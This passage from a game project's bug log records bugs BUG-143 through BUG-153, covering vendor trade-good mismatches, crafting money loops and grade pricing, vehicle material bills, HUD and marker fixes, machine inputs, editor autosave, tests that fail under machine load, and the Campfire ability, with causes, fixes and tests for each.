ingots, cotton cloth, nails and steel pipe.

**Effect:** nothing breaks, which is why it went unseen. The vendor's catalog
(`GuiState::vendor_goods`, built in `lib.rs`) keeps only goods present in BOTH
files, so the 140 are dropped without a word, and a player can never buy or
sell clay, fibre, lumber or brick at a trading post.

**Fix:** all 140 resolved. 64 renamed to the item they mean (clay_0 to
clay_raw_0, lumber_0 to wood_plank_0, brick_0 to stone_brick_0 ...); 26
added to items.csv as real materials (sulfur, saltpeter, tin, lead and zinc
ores, gems, resin, plywood, tin and bronze ingots, linen and silk cloth,
steel and ceramic plate, and four that other data already named: poultice_0
and med_kit_advanced_0 from medical.ron, lockpick_0, sextant_0); 50 removed
(fantasy goods, armour and weapons with no item or equipment stats, building
pieces the construction editor makes from planks and bricks, foods with no
nutrition profile, and a generic key that would open every metal-key lock).
Three renamed goods were repriced so they create no new buy-craft-sell loop
(wood_plank_0 3, carbon_fiber_sheet_0 20, boat_sailboat_0 300). The vendor
now has 250 goods, every one an item. Test
`systems::economy::tests::every_shipped_trade_good_is_an_item` reads both
shipped files through the game's own loader and fails on a missing or
duplicated id; seen red on the original files ("140 trade goods ... are not
items"). Old ids still named elsewhere were renamed too: processor_0 to
cpu_0 in medical.ron and tech_tree.ron, torch_0 to torch_handheld_0 in
tech_tree.ron. Left for the food work: herbal_tea_0 (named by medical.ron and
tech_tree.ron, no item yet), and lock_types.ron's brass_key_0 (no item yet).

Also found by the same checks, smaller: the water pump's card said 12 L/min
while its own water port and the self-sufficiency data say 2 L/min (fixed
2026-10-04 in `home.ron` and `home_solo.ron`; `home_outline.json` had listed
it as a contradiction to fix since September).

## BUG-144: the Library quotation gate blamed quotes on the wrong source, and read prose between quotes as a quote (FIXED v0.1452.2, found 2026-10-04)

**Seen:** `scripts/check-library-quotes.js` reported 6 problems after two
Library batches merged, which made `just preflight` fail. None was a real
restate-only quotation:

- Two were public-domain quotations ("The CDC's wording: ...", "the USDA
  guide adds: ...") blamed on NCHFP and Penn State, named a sentence or two
  earlier.
- Two were the prose BETWEEN two short quotes, e.g. Gildan's "Heavy Cotton"
  T-shirt ... its "safety" colours, and the cell text after "vegan
  leather" in a table.
- Two named a claim in order to correct it or to say which claim a source
  is cited for.

**Why:** the pairing was a regex, `/"([^"]{20,})"/g`, which after failing
on a short quote restarts one character later and takes the closing mark as
an opening one. The attribution took the first restate-only source named
ANYWHERE in the 220-character lookback (longest name first) and did not know
the quotable sources at all, although its own comment said "the nearest
recognisable source name".

**Fix:** marks are paired in order within a paragraph; the source is the
NEAREST name before the quotation among every registry source, with short
deliberate aliases for the quotable publishers (CDC, USDA, EPA, OSHA, NIOSH,
FEMA, USGS) matched as whole words; only a nearest `use: facts` source is
flagged. The logic is exported and `scripts/tests/check-library-quotes.test.js`
(8 tests, in `just preflight` and `just check-library-quotes`) holds the
cases; three of them were seen failing against a copy carrying the old
pairing and attribution. With the fix the real Library had 2 reports, one
new (a guide quoting its own former wording, hidden before by the
desynchronised pairing); those two and the 95-percent source-list line got
`quote-ok` markers with their reasons. 0 problems.

## BUG-145: recipes turn vendor-bought inputs into goods that sell back for more (FIXED v0.1455.0, found 2026-10-04)

**Seen:** while fixing BUG-143, a check over every recipe whose inputs the
vendor sells found six where buying the inputs (at 1.25x base) and selling
the result (at 0.5x base) makes money, before BUG-143 and after it:

| Recipe | Inputs cost | Sells for |
|---|---|---|
| craft_stim_pack | 13 | 85 |
| craft_antibiotics | 13 | 50 |
| craft_painkillers | 11 | 40 |
| build_spacecraft_pod | 876 | 2500 |
| build_motorcycle_full | 364 | 400 |
| make_wire | 13 | 15 |

**Why it matters:** an endless money loop at any trading post. In a shared
world it inflates everyone's prices.

**There were 24, not 6.** Counting only recipes whose inputs the vendor sells
misses most loops: an input it does not sell can usually be crafted from goods
it does (buy logs, saw planks, build a bow; buy copper ore, smelt, make servo
motors, build a light mech that sold for 4000 from 1317 of goods).

**Fix:** test `no_recipe_resells_for_more_than_its_inputs_cost`
(`crates/humanity-systems/src/economy/mod.rs`) works out every item's cheapest cost, buying
it or crafting it from cheaper inputs with byproducts credited, through the
runtime's own loaders and the vendor's own price functions, and names every
recipe whose outputs sell for more; it also fails on a cycle of recipes that
makes goods from nothing and on fewer than 300 recipes checked. Seen red on
24. Fixed by repricing 22 outputs.

That first fix left vehicles absurd (a spacecraft pod cheaper than a sedan),
because the vehicle recipes put 38 to 203 kg of parts into vehicles of 180 kg
to 50 t. All 25 vehicle recipes now carry a bill of materials of 1.0 to 1.25
times the vehicle's weight, and every vehicle sells for between its parts'
cost and twice it (tests `vehicle_recipes_weigh_what_the_vehicle_weighs` and
`no_vehicle_sells_for_less_than_its_parts`, each seen red). Vehicles now cost
3 to 26 times their old prices (a motorcycle 2500, a light mech 120,000),
still below real-world prices on the project's own wage scale.

**Left:** quality grades still loop (BUG-146), and the big vehicles can no
longer be hand-crafted from the backpack (BUG-147).

## BUG-146: a better craft grade still makes a money loop at the vendor (FIXED (merging in v0.1463.0), found 2026-10-04)

**Seen:** while fixing BUG-145. The vendor pays 0.5x a good's price times its
craft grade (`data/manufacturing.ron`: good 1.5, excellent 2.5, masterwork
5.0), so a crafted good loops at good grade once its price is over 1.33x its
parts, and at masterwork once it is over 0.4x. On the v0.1455.0 data, good
grade loops in about 33 recipes, excellent 67, masterwork 115; every vehicle
(priced at up to 2x its parts) loops at good grade and above. The BUG-145
test checks standard grade only, on purpose.

**Why it is not just a price:** a skilled crafter turning cheap inputs into
valuable goods is real labour value and should pay. What makes it a loop is
a vendor that buys any quantity at a fixed price. The fix belongs in how the
vendor values grade and quantity (a price that responds to how much of a
good it already holds, or grade paid on labour rather than on the whole
price), not in lowering every price below 0.4x its parts.

**Fix:** the trading post pays a better grade its multiple of the standard
price only up to a ceiling set by what the good's parts cost there
(`crates/humanity-systems/src/economy/parts.rs`). At a grade whose multiple is m it pays
the smaller of m times the standard price and the parts' price less the
standard good's shortfall divided by m. Made from parts bought at the post,
a standard good comes back (parts minus standard) short of what the parts
cost; a good one comes back two thirds of that short, an excellent one two
fifths, a masterwork one fifth. So no grade sells back for more than its
parts cost; wherever the parts cost more than a standard good fetches,
every grade fetches more than the one below it; and where the parts cost
far more than the good sells for (most hand tools) a grade is paid its full
multiple. A hammer (parts 16.50 at the post) now fetches 2, 7, 10, 12 and 14
from poor to masterwork, where a masterwork fetched 35; a motorcycle (parts
1560.79) 500, 1250, 1353, 1436 and 1498. Poor and defective are unchanged.

The parts price is the least it takes to make the good from goods the post
sells, over every recipe that makes it, with each input at its cheapest
(the BUG-145 walk, moved from its test into `parts::cheapest_costs` so the
game and the checks share one). It is worked out once when the data loads
(`engine::registries`, `TradeGoodsRegistry::with_parts_prices`). A sale
settles through `TradeGoodsRegistry::vendor_buy_price_graded`, and the
trading post window lists the same price (`GuiTradeGood::parts_price`, both
through `parts::graded_pay`; filling that field in the vendor catalog is the
one `src/lib.rs` line, the catalog being built nowhere else), with a line
saying a better grade never fetches more than its parts cost there. The
grade multiples stay the data's (`data/manufacturing.ron`, whose notes now
say how the post uses them); the rule added no new number.

Why not the two suggestions above: a stock-driven price still pays the
first sales in full (a masterwork vehicle's first sale paid about four
times its parts), so it bounds the loop without closing it; and a bonus on
the labour share pays nothing for most hand-made goods, which are priced
below their parts, while still looping on the vehicles, priced up to twice
theirs. Keeping its bids under its own asking price for the parts is the
rule any dealer that both buys and sells has to keep, and it needs no
memory of the post's stock, so nothing new is saved per game; a demand
curve could sit on top of it later. The economy has no realism modes to
pair it with; Creative and Dev crafting take no inputs, so selling what
they make stays free money by those modes' design, as before.

**Tests** (in `crates/humanity-systems/src/economy/parts.rs` unless named):
- `no_grade_sells_back_for_more_than_its_parts_cost`: for all 350 recipes
  whose inputs the post sells or can be made from them (78 of them make a
  graded good it buys) and every grade, ungraded and the six of
  `data/manufacturing.ron`, a player with credits for 50 rounds buys the
  parts at the cheapest, makes the recipe, sells all it makes back through
  `vendor_sell` and goes round again while they can pay; their balance may
  never rise above where it started. A recipe's other outputs are credited
  at the most the post pays for them at any grade, so a graded by-product
  could not hide a loop. Seen red with `vendor_sell`'s old body: 133
  (recipe, grade) loops, 25 at Good, 43 at Excellent and 65 at Masterwork,
  among them all twelve vehicle recipes at Excellent and Masterwork and ten
  at Good (a light mech from 74,960.55 of parts sold for 300,000 at
  Masterwork).
- `a_masterwork_still_fetches_more_than_a_standard_good`: a masterwork
  hammer sold through `vendor_sell` fetches more than a standard one; for
  all 87 durable goods the post trades each grade from poor up fetches at
  least what the grade below does, and the 80 whose parts leave room fetch
  a masterwork premium. It cannot fail on the old pricing (a masterwork
  paid five times standard), so it was seen red on a variant that paid no
  premium ("a masterwork Hammer fetches 7, no more than a standard one
  (7)"), with the loop check green there: neither check can be met by
  giving up the other.
- `engine::registries::tests::the_loaded_trading_post_caps_a_grade_by_its_parts`:
  the game's own loader gives the trading post its parts prices. Seen red
  with them left out of the load ("the game's trading post has no parts
  price for the hammer").
- `the_grade_rule_on_hand_numbers` pins the rule on the hammer's numbers;
  `systems::economy::tests::a_sale_is_priced_by_grade` now checks a sale
  against the graded price (seen red on the old body: a masterwork paid
  35, not 14). BUG-145's checks pass on the moved walk.

**Noticed on the way, not checked:** the BUG-145 walk prices tap water as
bought (2 credits a litre), but a craft draws it from the home's tanks.
Counted at nothing, three recipes would come out ahead at standard grade
(`cook_honey`, a litre of water into honey that sells for 2;
`craft_antibiotics`; `craft_healing_potion`). Whether that is a loop in
play depends on what refilling the tanks costs, which is modelled as a
closed loop (`systems::life_support`), and was not looked into here.

**Review fixes (2026-10-05, the second seam review of the day's merges): it
is a loop, and the walk now sees it.** Refilling the tanks costs the player's
credits nothing. The tanks are filled by the home's own well pump (2 L a
minute on 10 W), its rain catchment and its air handlers' condensate
(`data/machines/home.ron`); the power that runs them comes from the home's
panels or, past those, the ship's reactor, which the fleet ledger meters as
worth on its own balance (`data/ship/fleet_ledger.ron`, 1.5 CR a kWh, about
0.0001 CR for the 0.08 Wh the pump spends on a litre), never against the
player's credits, and the ledger lists no water at all. A hand craft at home
and an automated machine both draw tap water from the tanks when the
backpack has none (`crafting::plan_inputs`, `fluids::draw_from_tanks`). So
the walk now prices it that way: the `tap` items of
`data/containers/fluids.ron` start at nothing (`parts::tap_water`,
`parts::cheapest_costs`), in the game's parts prices
(`TradeGoodsRegistry::with_parts_prices`, which reads the same file the
crafts do, disk first) and in both loop checks. Priced so, on the recipes as
they stood, `no_grade_sells_back_for_more_than_its_parts_cost` found 19
(recipe, grade) loops and BUG-145's `no_recipe_resells_for_more_than_its_inputs_cost`
three recipes: `cook_honey` (a litre of tap water into a jar of honey that
sells for 2, made from nothing), `craft_antibiotics` (flour and sugar, 6.67
at the cheapest, and three litres into five antibiotics that sell for 10)
and `craft_healing_potion` (through honey made from water: 6 of seeds into a
medkit that sells for 7). Both checks now pass with tap water free; each
names the red run in its doc comment. A third,
`parts::tests::the_games_parts_prices_count_tap_water_as_a_craft_gets_it`,
holds the game's own parts prices (the registry `engine::registries` builds)
to the walk with tap water free, because the loop check prices its own walk:
with the tap items left out of `with_parts_prices` the loop check stayed
green, and this one was red ("bandage_0: the game's parts price is not the
walk's with tap water free (left: Some(0.4), right: Some(0.25))").

The two recipes are now real rather than repriced:
- **Honey comes out of honeycomb.** `cook_honey` is now "Crush and Strain
  Honey": one `honeycomb_0` (new: the capped comb of one deep Langstroth
  frame, 3.05 kg, "Each deep frame can hold 6 pounds of extractable honey",
  Howland Blackiston, with about 327 g of wax, Jamie Ellis's 0.37 g a square
  centimetre of comb, American Bee Journal, July 2025) gives five 0.5 kg jars
  of honey and one block of beeswax, by hand with a utility knife to cut the
  comb out (Keeping Backyard Bees' crush-and-strain list: a long serrated
  knife, a potato masher, two buckets, a strainer; the game has none of the
  last three to name). Beeswax joins the byproduct lint, which holds the
  recipe to its mass (2.8 kg out of 3.05 in). No hive in the game fills
  frames yet, so the trading post sells honeycomb at the honey and wax it
  holds (base 29: it sells for 37, and what it makes sells back for 12).
- **No recipe makes antibiotics.** `craft_antibiotics` (Culture
  Antibiotics) is gone: nothing cultured at a chemistry set from flour and
  sugar is an antibiotic, which an industry makes and a prescription gives.
  The trading post sells them, and `craft_medkit_full` packs bought ones. The
  Home page's "What one home cannot close" medicine entry
  (`data/self_sufficiency/cannot_close.ron`) and the Library's Preventing and
  Spotting Infection now say so. Their base value stays 5, which BUG-145 cut
  from 20 only to stop this recipe looping; with no recipe it could rise
  again, a pricing call left open.
`craft_healing_potion` no longer loops once honey costs what it does (13 of
inputs against 7), though it is still not a real recipe (wheat seeds, honey
and water into a medkit); it is left for a pass over the medicine recipes,
with `craft_painkillers` (water, coal and salt into ten painkillers) and
`craft_stim_pack`, neither of which loops.

## BUG-147: the big vehicles cannot be hand-crafted from the backpack (FIXED v0.1457.0, found 2026-10-04)

**Seen:** after the vehicle bills of materials (BUG-145) became realistic. A
manual craft draws only on the backpack (36 slots, about 65 L). Only the
bicycles, hand cart, sled and e-scooter fit; a spacecraft pod needs about
158 slots and 2200 L, a freighter about 2132 slots and 29,000 L. The boats
were already over 65 L before. Every vehicle, spacecraft and the locomotive
included, is built at `workbench_0`.

**Not affected:** the default Dev play mode, where crafting takes no inputs;
the automation path, which already counts home storage.

**Fix:** a hand craft draws on the home's storage too, the way the machines
and the build menu already did (`crates/humanity-systems/src/crafting/home_store.rs`): the
backpack first, then home storage, then the tanks for tap water, spending
exactly what the recipe needs. What the backpack cannot take of the result
goes to home storage with the crafter's grade (a new channel beside the
machines', `home_stock_hand_made`, filed by `receive_machine_outputs`); the
three kit vehicles still roll out in front of the crafter. It counts only the
player's own home and only where they are: aboard with the home on this ship.
On a planet, in open space and as a guest on a shared ship (home put away),
only the backpack counts, and a craft whose result would not fit is refused
before anything is spent, as before. A short craft now says what is short and
where it looked. The Crafting page shows each input's split between backpack
and storage, what is missing, and where the result will go. Found on the
way: the `home_stock` mirror counted chests built on a planet, so the home's
machines and the build menu could draw on what was on Earth; they are left
out now (`inventory::placed::stock_counts`, `uses::planet_store_paths`).
Tests in `crates/humanity-systems/src/crafting/home_store_tests.rs`, each seen red.

**Review fixes (same day):** a result bigger than the whole backpack (a pod)
that finishes, or is asked for, where home storage does not count no longer
says "make room": it says home storage takes it once the player is back at
their home, and why it does not count here. A guest's put-away home now
serves as no crafting station (its machines and the pieces built in it,
`engine::built_uses::station_types_here`), matching its storage and tanks. A
guest's build aboard counts only the pack, as the structures list already
did (`ConstructionSystem`). The Tools card and the greyed-button line name
tools readably ("Wrench Adjustable"), as the Ingredients card names parts.

**Left:** the right station per vehicle class (a shipyard for the
spacecraft, a boatyard for the boats, rather than every vehicle at
`workbench_0`); a vehicle filed in home storage is an item in the Barn, not
yet something to launch or drive (only the three kit vehicles are); a
confirmed trade offer is still not reserved from crafting (backpack-first
can spend offered items, which withdraws the confirmation, BUG-114's guard).
The `assemble_*` kit recipes have the same toy bills of materials (a 1497 kg
car from 81 kg of parts) and are not yet covered by the weight test.

## BUG-148: the home marker never shows from the ground: it is cut off at the render distance (FIXED v0.1459.0, found 2026-10-04)

**Seen (by reading the code, during the fact check of the navigation guides):** the
tracked Home Station ring, which is meant to show the way and the distance to your
home in orbit, is projected with the gameplay camera. That camera's far plane is the
Render distance setting, 500 m by default and 2,000 m at most (config.rs ~996, ~1573,
applied at boot, lib.rs ~1726 and ~16389), and it uses reverse depth (camera.rs ~493),
so anything past the far plane gets a negative depth, which hud.rs ~1119-1120 rejects.
The station is about 36,000 km up, so from the ground the ring never appears and
nothing shows the way home.

**Fix (d7ee64a38):** `hud::marker_placement` places a tracked marker by direction: it
reads clip x, y and w, which a perspective projection builds without the near or far
plane, and never z. In view the ring goes where the target projects; off screen or
behind, it is pinned to the screen edge on the side to turn toward, with an arrow, and
its label stays on screen. The distance reads "36,000 km". Tests, each seen red first:
`marker_and_mode_tests::a_tracked_station_36000_km_away_draws_its_marker` and
`a_tracked_station_behind_the_player_is_pinned_to_the_screen_edge` ("none was drawn").
Probe vantage `silverdale-home-marker` shows it from the ground: "Home Station ·
38,240 km".

## BUG-149: the Dev page's Land and Travel leave fly mode on while the HUD reads WALK (FIXED v0.1459.0, found 2026-10-04)

**Seen (code reading, the same fact check):** the Dev page's Land and Travel buttons set
fly mode on (lib.rs ~5965-5966, ~6082-6083) and lib.rs ~3571 keeps it on every frame,
while the HUD still reads "WALK x1 [F9 to fly]" (hud.rs ~374-387). With fly mode on: no
footsteps (the stride meter needs it off, lib.rs ~15693-15695), the weather never reaches
body heat (survival_env.rs ~178-181 uses the indoor default), and swimming runs at 5 m/s
instead of about 2.5 (lib.rs ~4830-4831 is the swim cap; walking is 5 m/s either way).
A player who lands believes they are walking. (The speed detail was corrected the same day
by the fixer of the navigation guides: the first version said walking.)

**Fix (d7ee64a38), the HUD half:** the movement line read only the F9 hover bit;
`hud::movement_line` now reads both, so it says FLY whenever fly mode is on ("FLY x1 -
gravity on [F9 to hover]"), and Travel's free flight in space shows "FLY x1" again.
Test `marker_and_mode_tests::the_movement_line_reads_fly_whenever_fly_mode_is_on`, seen
red first (it read "WALK x1 [F9 to fly]").

**Still open (lib.rs, not touched by the fix):** Land should put the player down in walk
mode; F9 should flip from `dev_fly_mode || dev_hover`, not the hover bit alone; turning
the dev tools off should clear `dev_hover` as well as fly mode; and the Dev page's "Fly
mode" checkbox hover text does not describe what it does.

## BUG-150: the home's machines take the player's carried items: the sawmill eats stocked logs (FIXED v0.1459.0, found 2026-10-04)

**Seen (code reading, the same fact check):** automated machines take their real inputs
from the backpack first, even in Dev mode (crafting/mod.rs ~1012-1025, ~1186-1196). The
home's sawmill runs Saw Planks by itself, 2 logs every 5 s (home.ron ~2023-2039 and
~3465, recipes.csv ~68), so the 10 logs the Crafting page's "Dev: stock all materials"
adds are gone within about 10 s, before a player can craft the raft that needs 6 of them.
In real life a machine takes what is put into it or what is in the store it is fed from,
never what is in your pockets.

**Fix (643cc524e):** automated machines count and spend their inputs from home storage
(and, for tap water, the tanks), never the backpack, in the session and through the time
away; the status line says where the machine looks ("waiting for Wood Log x2 in home
storage"). The drone unloads into home storage when the home has it, so the drone,
smelter and workbench chain still runs, and the first quest's "Acquire 3 iron ore" step
counts home storage as well as the backpack. Tests, each seen red first:
`machine_inputs_tests::the_sawmill_saws_the_stored_logs_and_leaves_the_carried_ones_alone`,
`a_machine_with_its_inputs_only_in_the_backpack_waits_for_home_storage`,
`through_the_time_away_the_machines_leave_the_backpack_alone`,
`drone_tests::the_drone_unloads_into_home_storage_when_the_home_has_it` and
`quest_tests::gather_counts_what_the_home_holds_as_well_as_the_backpack`.

**Still open, smaller:** "Dev: stock all materials" supplies no tools, and since BUG-147 a
craft's parts come from home storage but its tools must still be carried.

## BUG-151: opening and shutting the build editor with no edit rewrote the home, ship and machine data files (FIXED v0.1459.0, found 2026-10-04)

**Seen:** by the first run of increment 4's new rig legs (the editor jump). The
editor's opening rebuild set `construction_structure_dirty`, and the choke point in
lib.rs armed the autosave on any dirty flag, so a minute after a player merely
opened and shut the editor, the autosave rewrote `data/homes/<kind>.ron`, the ship
file, `data/machines/home.ron` and `data/machines/ship.ron`, dropping their comments.
In a checkout (the rigs' data folder is the checkout) that rewrote four tracked files.

**Fix:** `arms_autosave(edited, entry_rebuild)` ignores the editor's own opening
rebuild (755018fa0). Test `engine::editor::autosave_tests::opening_the_editor_is_not_an_edit`,
seen red: "the editor's own rebuild as it opens armed the autosave".

## BUG-152: three tests fail under machine load, not on their code (FIXED next release, found 2026-10-04; the rig judges of the same class split out as BUG-161, FIXED 2026-10-20)

**Seen:** while increment 4's fixes were checked, with other builds running: the media
seek tests `a_seek_lands_where_it_was_asked_and_the_picture_agrees`,
`a_seek_with_no_keyframe_in_the_window_still_arrives` and once
`seeking_while_paused_shows_the_frame_it_landed_on` (they wait 5 s of wall-clock time
for frames), and the fleet ledger's `the_fleet_ledger_end_to_end` ("rate_limited",
features.rs ~1980). Each passed alone and on reruns; src/media was unchanged.

**Why it matters:** a check that fails on a busy machine teaches people to rerun it
until it is green, which is how a real failure gets waved through.

**More of the same class, seen the same night:**
- Relay storage tests fail with "failed to build SQLite read pool: timed out waiting
  for connection" when several test builds run at once (world-friction lane, 5
  failures in one run; 8 of 8 passed alone).
- The co-presence rig's `steady_speed` and `meet_steady_speed` judges. v0.1459.0's
  first `--plots` runs, with ten agents compiling, drew the game at 6 to 16 fps with
  single frames of 160 to 465 ms, and three of six orders failed those two checks
  (the remote walker extrapolated to 1.1 to 2.4 m/s against 1.4). The rerun with
  every cargo, rustc and link process held at BelowNormal priority (a scratchpad
  loop, deprioritize-builds.ps1) drew 16 to 24 fps and passed 88/88 in every
  order. The judge cannot tell a starved machine from a regression. (Split out
  2026-10-05 as BUG-161, FIXED 2026-10-20: they are a rig's judges, not cargo tests.)

**Causes (found 2026-10-05, each reproduced under a deliberate load:** CPU-burning
node threads, and for the relay three copies of its 556-test suite running at once):
- **The media seek tests** gave the decoder a fixed 3 or 5 s of wall-clock time to
  reach a seek target while the player's clock (an `Instant`) ran on. A busy machine
  decodes slower than that and the wait ran out. Under 96 burner threads with two test
  processes at once, 20 of 20 runs failed: `a_seek_lands_where_it_was_asked...`,
  `a_seek_with_no_keyframe_in_the_window...`, `seeking_while_paused...` and
  `seek_to_start_rewinds_and_replays` in all 20, `a_short_preroll...` in 15, every
  failure a wait running out ("frames resume after a seek", "the fallback still
  delivers", "a paused seek still shows a frame", "never got past 0.4 s"). The landing
  bound itself never failed: the 4-frame queue keeps the first frame within four
  frames of the target.
- **`the_fleet_ledger_end_to_end`** sends two gives back to back and expects the 200 ms
  limit to turn the second away. The limit measures the time between the relay
  REACHING the two, which is the time it spends on the first: writing it to SQLite and
  flushing it to disk, 2.4 ms on an idle machine. In a reproduced failure that write
  took 437 ms and the second give went through. Beside three relay suites and 64
  burner threads, 6 of 16 runs failed with exactly the reported assertion (the limit
  saw the two 310 to 702 ms apart; in the closest passing runs, 169 and 179 ms).
- **The relay storage tests:** r2d2's `Pool::build` returns only once all 8 read
  connections are open, and gives them `connection_timeout` (5 s); three worker threads
  per pool open them, and every test that opens a database builds a pool. With three
  relay suites at once under load, building a pool took 3.3 s at the median and up to
  5.6 s, and 335 of 1,013 builds failed, every one with no error from SQLite at all.
  In the unchanged suites, 373 of the 375 failures across three runs were this; the
  other 2 were the fleet ledger's.

**Fix (no tolerance widened, no timeout lengthened):** the media and pool tests now wait
on the work's own progress, and fail as stuck only when it stops (30 s with no picture
decoded, or no connection opened) or, for the media waits, when the decoder goes round a
loop or a wait passes an absolute two-minute backstop. The fleet ledger test's fix is of
another kind: its rate limit reads a clock the test moves, while its waits for the
relay's answers keep their 5 s of wall-clock time (`next_game_of`, `wait_until`), so
that test is not free of the wall clock.
- `crates/humanity-core/src/test_clock.rs`: `ManualClock`, a clock a test moves by hand. Test builds only.
- Media (`src/media/mod.rs`, `src/media/tests.rs`): the player's `Clock` reads a test's
  manual clock when it has one (`VideoPlayer::use_manual_clock`, `#[cfg(test)]`; the
  product reads `Instant::now()` exactly as before). The seek tests hold the clock at
  the target and wait on the DECODER (`wait_for_frame_at`: pictures decoded, end of
  pass, thread alive), with no wall-clock budget for the work. A wait still cannot hang
  the run: it fails when the decoder produces no picture for 30 s (stopped), more than
  120 pictures during the wait (twice the fixture's 60 frames: going round a loop), or
  after two minutes in all. The picture cap and the backstop came from the 2026-10-05
  review, which hung the run by injecting a restart where the awaited frame would be
  queued (the stall check counted the looping decoder's pictures as work);
  `a_decoder_going_round_a_loop_fails_the_wait_instead_of_hanging_the_run` keeps that
  fault in the suite. Every check is kept and the landing one is now exact: the first
  frame after a seek is the first frame at or after the target (it was "within 0.35 s
  after it"), and the clock reads the target exactly (it was "within 50 ms"). The paused
  seek keeps the wall clock, because only the wall can show a paused clock standing
  still, checks its position did not move, and since the review seeks to 1.21 s,
  BETWEEN two frames, so only `show_next_frame` can hand out its frame (1.2333 s): at
  1.2 s, a frame time, that frame was due at once and the test passed with the arm
  taken out. Seen red at 1.21 s with the arm taken out. The fallback seek lands exactly
  too since BUG-158 (found on the way) was fixed.
- Relay: the perception rate limit reads `RelayState::perception_now()`, which a test
  can point at a manual clock (`perception_clock`, `#[cfg(test)]`). The ledger test
  moves it 250 ms where it used to sleep, so the gives meant to arrive together are
  0 ms apart however long the relay takes over the first.
  `the_give_limit_reads_the_test_clock_not_the_wall` (fleet_ledger_tests.rs) pins the
  hook; seen red with `perception_now` reading the wall, which also fails the ledger
  test on every machine (its repeated give comes back `rate_limited`).
- Pool (`src/relay/storage/pool.rs`): `build_read_pool` builds through `build_pool`,
  which in a test build builds the same pool (the product's builder: same manager, size,
  checkout timeout and checkout validation) with `build_unchecked` and waits for its
  connections to OPEN, failing only when none has opened for 30 s (`build_for_tests`;
  its error handler logs as the product's does and also keeps the newest error for that
  message); the product still uses `build` and its 5 s (`build_by_deadline`).
  `a_pool_whose_connections_open_slowly_is_waited_for_in_tests` (700 ms a connection
  against a 1 s limit) builds through `build_pool` and passes, and its control shows the
  product's build failing the same pool; seen red with `build_pool`'s test arm switched
  back to `build` (it used to call `build_for_tests` directly, so that switch failed
  nothing: the review). `the_products_build_gives_up_at_its_deadline_and_opens_a_real_database`
  runs the product's build, which nothing else in a test build does; seen red with it
  bypassed.

**Loaded loops after the fix, same loads:** the media seek tests 40 of 40 runs passed
(about 24 s a run instead of 4: the tests waited for the decoder instead of failing);
the ledger test beside three relay suites 16 of 16 passed; the three relay suites
themselves passed 558 of 558 tests in each of 3 runs (375 failures before). Idle:
`cargo test --features native --lib` 3,141 passed, `just verify-relay` 2,226 passed.
These loops ran before the review's changes (the picture cap, the backstop, the paused
seek at 1.21 s, the pool's two tests), which were checked idle only.

**Split out:** the co-presence rig's steady-speed judges above are a rig's judges, not
cargo tests, and this fix does not touch them: BUG-161, FIXED 2026-10-20 (a starved capture
now reads CONTAMINATED, never a pass and never a FAIL, and the rig holds builds at
BelowNormal for the length of each capture).

**Seen while measuring:** the test runs' temporary databases piling up in the temp
folder, filed as BUG-159. Not the cause here (opening a file there took the same 42
microseconds as in an empty folder).

## BUG-153: the Campfire ability promises a fire with warmth and light, and only heals 3 health (PARTLY FIXED (merging in v0.1463.0), found 2026-10-04)

**Seen (code reading, by the check of the heat, fire and fuel guides; confirmed by the
orchestrator):** `data/abilities.csv` row `campfire` is described as "Build a campfire that
provides warmth light and slow healing". It is a non-offensive ability, so casting it
(`crates/humanity-systems/src/abilities.rs`, the self-castable arm) spends 15 energy and restores its
`healing_base` of 3 health, and nothing else: no fire is placed, nothing warms or lights,
and the `campfire_warmth` status effect (`data/status_effects.csv`) is applied by no code.
For a new character it sorts first among castable abilities, so it sits in hotbar slot 1.

**Fixed (2026-10-05):** the ability now builds a real campfire, and the fire is a heat
source the body heat model sees. Step by step:

1. The engine works out where it goes when the cast is pressed: the spot a piece in hand
   would be placed at (`engine::build_place::publish_cast_spot`, the same
   `planet_build::ghost`), handed to the ability system in `abilities::BUILD_SPOT_SLOT`.
   An ability row names what it builds in the new `builds` column of `data/abilities.csv`.
2. The cast goes through the one build path every piece takes, now
   `construction::begin_build` (moved out of the ConstructionSystem's tick): the
   `campfire` blueprint (`data/blueprints/basic.ron`, 6 Raw Stone and 3 Wood Logs, as
   `data/structures.csv` always listed it) is refused with the reason, and nothing spent,
   aboard the ship, under a built roof, where there is no air to burn, or without the
   materials; otherwise its materials leave the pack and its scaffold goes up. Only then
   are the 15 energy spent and the cooldown started. No heal: `healing_base` is 0.
3. Finished, it is lit with its own three logs (2 h), burns them down on the game clock,
   and goes out; E at it puts another log from the pack on (it holds four) and relights
   it when out (`crates/humanity-systems/src/construction/fires.rs`). Its fuel is saved with it and burns
   down while the game is closed.
4. While it burns it radiates 16 kW (a Forest Service campground fire ring's burn rate,
   NIST's effective heat of combustion and radiative fraction for wood; the sources are
   in the module's doc), falling off as the inverse square, and `engine::survival_env`
   adds it to the mean radiant temperature of a person near it. On a clear, calm 0 C
   night that is about 16 C at 1.5 m and nothing at 20 m; an out fire gives nothing.
5. The dead `campfire_warmth` effect is deleted, and the description says what it does.

Tests, each seen red on the code before the fix:
`the_campfire_ability_builds_a_campfire_outdoors_from_the_pack`,
`a_campfire_cast_that_cannot_build_spends_nothing` (`crates/humanity-systems/src/abilities.rs`);
`a_campfire_by_a_cold_night_keeps_a_body_warmer_than_one_20_m_away` and
`an_out_campfire_gives_no_heat` (`src/engine/survival_env.rs`); with the fire's own
burning, fuel, take-down and warmth tests in `fires.rs`.

**The seam review after the merge (2026-10-05) found five places where the game still broke
what the Library guides promise, all fixed the same day:**

- **A1: a roof could be built over a campfire after it was built.** The outdoors rule was
  asked only about the piece being built, so three walls round a burning campfire (allowed:
  no roof yet) then took a roof, the fire burned on under it, and the person under that roof
  got Sheltered plus the fire's 16 kW. A campfire could also go up under a roof that was
  still a scaffold (`shelter_at` counts only finished pieces), and a fire just outside a
  closed hut warmed the person inside, through the wall. Now a fire stands in the open for
  its whole life: (a) a shelter piece is refused where it would be a roof over a campfire,
  burning, out or still going up (`construction::roofs_over_outdoors_piece`, in
  `begin_build` and the placing hint), with the campfire's own reason, "it would roof over
  the Campfire, which needs open sky over it, because under a roof its smoke would fill the
  shelter"; (b) a campfire is refused under a roof that is still going up
  (`uses::roof_over` counts roof scaffolds); both use one overhead rule, `uses::covers_spot`,
  which `shelter_at` now uses too; (c) a fire's warmth reaches only a person it has a clear
  straight line to: one line from the fire's radiating centre to the person's middle,
  tested against every finished piece's boxes as drawn and walked into (an open door lets
  it through, a shut one and a window's glass do not; a scaffold does not block), in
  `fires::warmth_at` (`blocked`), which is what `warmed_by_fires` takes. Refusing the roof
  was chosen over letting the fire smoke and go out under it, which would need smoke.
